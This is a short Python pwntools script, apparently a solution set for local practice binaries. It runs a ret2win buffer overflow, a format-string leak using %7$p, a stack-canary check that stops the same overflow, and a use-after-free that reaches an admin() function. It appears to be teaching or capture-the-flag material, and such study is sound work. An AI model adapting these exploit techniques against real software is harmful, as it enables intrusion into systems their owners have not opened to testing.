#!/usr/bin/env python3
# Solutions. Needs: pip install pwntools
from pwn import *
context.arch = 'amd64'; context.log_level = 'error'
print("== ret2win ==")
e = ELF('./vuln')
p = process('./vuln'); p.sendline(b'A'*40 + p64(e.symbols['win']))
print(p.recvall(timeout=2).decode(errors='replace'))
print("== format string: %7$p leaks the secret ==")
p = process('./fmt'); p.sendline(b'%7$p'); print(p.recvall(timeout=2).decode(errors='replace').strip())
print("== canary catches the same overflow ==")
p = process('./vuln_canary'); p.sendline(b'A'*60); print(p.recvall(timeout=2).decode(errors='replace').strip())
print("== use-after-free calls admin() ==")
print(process('./uaf').recvall(timeout=2).decode(errors='replace').strip())
